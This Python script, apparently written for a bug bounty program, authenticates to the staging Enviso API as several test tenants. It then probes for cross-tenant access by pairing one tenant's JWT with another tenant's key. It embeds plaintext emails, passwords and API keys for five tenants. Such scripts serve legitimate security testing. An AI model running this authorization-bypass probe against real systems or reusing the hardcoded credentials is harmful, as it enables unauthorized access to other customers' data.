"""
Enviso API Authentication Script for Bug Bounty Testing
Uses RSA encryption of SHA256 hash for API authentication
"""
import base64
import datetime
import hashlib
import json
from datetime import datetime, timezone

try:
    from Crypto.PublicKey import RSA
    from Crypto.Cipher import PKCS1_v1_5
except ImportError:
    print("Installing pycryptodome...")
    import subprocess
    subprocess.run(["pip", "install", "pycryptodome"], check=True)
    from Crypto.PublicKey import RSA
    from Crypto.Cipher import PKCS1_v1_5

import requests

# Test Tenant Credentials from Bug Bounty Program
TENANTS = {
    'amusementpark': {
        'name': 'Intigriti AmusementPark',
        'email': 'Gantner.Intigrity+AmusementPark@gmail.com',
        'password': 'd5IFoH%ZH2YO',
        'api_key': 'U4UZXl6SHESlNbYGxlKUFw==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQC5Cgsk9aILmF4mwlHaGGVxjtxC
47ka2WScMUc0/bOCA1I8127XomXOKC2X8B4Zq0xt4CShiV8HyGhI15LnjjWKVpOw
hyjJfrmK5rNy26lw6S8goTX36ZrFK37zL/9hSUsvKCFu7krHqSZ0xz8Pse/sgWu2
yArbVWyUqU/KScTIZwIDAQAB
-----END PUBLIC KEY-----"""
    },
    'attraction': {
        'name': 'Intigriti Attraction',
        'email': 'Gantner.Intigrity+Attraction@gmail.com',
        'password': 'wXT2K@hp@0bx',
        'api_key': '5hY6TIlFH0iiJspcTpJDIQ==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQDVNs0dPcjseNHyLNC1UtTkpubj
iZaSMIJkEjsXLrXeg5LEhIF71z6DYSIHr7wQz8xQquLNAc6ZkJ9GE5nebRWpbKLE
3eEp7TihTRo91TjRcmEhszHoxWTio8XPw3Iv8QHz7xVVXz/EqBcvUH6PFOXwgLZx
gHM7f/bUP3lnfjZxewIDAQAB
-----END PUBLIC KEY-----"""
    },
    'zoo': {
        'name': 'Intigriti Zoo',
        'email': 'Gantner.intigrity+zoo@gmail.com',
        'password': '6fXVV1r3s0*e',
        'api_key': 'o1yNoE4iSkaEcYSX4k0MOw==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCDDn68uyvkoauRt/QsT0WfEj4d
FrCR6/9gd3EOeOLt4FcRgqbocQ62qmTVoyPcN5ikUIYke7CtC7815XA8b7/aZ5U1
1BKykoe22qdtI5yTU2YSx9tGsqhPE9g5NeMSYGrMQZBhJP8XdRrCJ22Vo2ryGna5
2T6qCHcTpte1LKwoBQIDAQAB
-----END PUBLIC KEY-----"""
    },
    'hotel': {
        'name': 'Intigriti Hotel (Reseller)',
        'email': 'Gantner.Intigrity+Hotel@gmail.com',
        'password': 'pWn640o&l!8h',
        'api_key': 'oG21r3Z2yUCGWwNZkcGidA==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCT0opOAySTPVEzJk3aAMIHwNBB
cr18BorIl2VuvSkjYjgfc2SBj9h9rqicvWzWNo6LhzDUJgG2sRQQgQ4BBU3EhPcn
0paz7E6fs3hTp/j08MbqTXGKdcl4l7/s2NGQ8o82e6kPU1vEU4PMiq5bnO/rcv7b
+95pVG1C7xs6ujZFRwIDAQAB
-----END PUBLIC KEY-----"""
    },
    'eloxx': {
        'name': 'eLoxx Intigriti Locker',
        'email': 'eloxx-intigriti@gantner.com',
        'password': 'eloxxBugBounty2022!',
        'api_key': 'gkExswVcXE20DoHXtFqMig==',
        'api_secret': """-----BEGIN PUBLIC KEY-----
MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCK1KHwdDjg3z/+nW+WUwtqO/5K
EnLQ/S9qIfNoap7QG6cB0/l6U8nYMyj+A4AvNm12gP7Mh7KUmG9cd2JFra2J+X4D
8ziHhZz7nL4t3UXVypRKz7V4161XtIMNqpZZoI34025cWXiPSiSk2Ym9PquRleYQ
uqAyyPcIK08caUTgbQIDAQAB
-----END PUBLIC KEY-----"""
    }
}

BASE_URL = 'https://api.staging-enviso.io'

def generate_signature(api_key: str, api_secret: str) -> tuple[str, str]:
    """Generate timestamp and RSA signature for API auth"""
    # Format: YYYY-MM-DDTHH:MM:SS.mmmZ
    timestamp = datetime.now(timezone.utc).strftime('%Y-%m-%dT%H:%M:%S.%f')[:-3] + 'Z'
    
    # Concatenate apikey_timestamp
    message = f"{api_key}_{timestamp}"
    
    # SHA256 hash
    sha_hash = hashlib.sha256(message.encode()).hexdigest()
    
    # RSA encrypt the hash with public key
    rsa_key = RSA.importKey(api_secret)
    cipher = PKCS1_v1_5.new(rsa_key)
    signature = base64.b64encode(cipher.encrypt(sha_hash.encode())).decode()
    
    return timestamp, signature

def login(tenant_key: str) -> dict:
    """Login to Enviso API and get JWT token"""
    tenant = TENANTS[tenant_key]
    
    timestamp, signature = generate_signature(tenant['api_key'], tenant['api_secret'])
    
    print(f"\n[*] Logging in as {tenant['name']}...")
    print(f"    API Key: {tenant['api_key'][:20]}...")
    print(f"    Timestamp: {timestamp}")
    
    response = requests.post(
        f"{BASE_URL}/authenticationapi/v1/login",
        json={
            'apikey': tenant['api_key'],
            'timestamp': timestamp,
            'signature': signature
        },
        headers={
            'x-api-key': tenant['api_key'],
            'Content-Type': 'application/json'
        }
    )
    
    print(f"    Response Status: {response.status_code}")
    
    if response.status_code == 200:
        data = response.json()
        print(f"    ✓ Got JWT Token (expires in 1hr)")
        return data
    else:
        print(f"    ✗ Error: {response.text}")
        return None

def test_cross_tenant(token_from: str, tenant_secret_to: str, endpoint: str = '/directsellingapi/v4/offers') -> dict:
    """
    Cross-tenant attack test:
    Use JWT from one tenant with x-tenantsecretkey from another tenant
    """
    print(f"\n[!] CROSS-TENANT TEST")
    print(f"    Token from: {token_from[:50]}...")
    print(f"    Tenant secret to: {tenant_secret_to[:50]}...")
    
    response = requests.get(
        f"{BASE_URL}{endpoint}",
        headers={
            'Authorization': f'Bearer {token_from}',
            'x-api-key': TENANTS['amusementpark']['api_key'],  # Use any valid API key
            'x-tenantsecretkey': tenant_secret_to,
            'Content-Type': 'application/json'
        }
    )
    
    print(f"    Response Status: {response.status_code}")
    print(f"    Response: {response.text[:500]}")
    
    return {
        'status': response.status_code,
        'body': response.text
    }

if __name__ == "__main__":
    print("=" * 60)
    print("ENVISO API SECURITY TESTING")
    print("=" * 60)
    
    # Test login for all tenants
    tokens = {}
    for tenant_key in ['amusementpark', 'attraction', 'zoo']:
        result = login(tenant_key)
        if result:
            tokens[tenant_key] = result.get('token') or result.get('accessToken')
    
    # If we got tokens, test cross-tenant access
    if 'amusementpark' in tokens and 'attraction' in tokens:
        print("\n" + "=" * 60)
        print("CROSS-TENANT ATTACK TESTS")
        print("=" * 60)
        
        # Use AmusementPark token but try accessing Attraction data
        test_cross_tenant(
            tokens['amusementpark'],
            TENANTS['attraction']['api_key']  # Using API key as tenant secret for test
        )
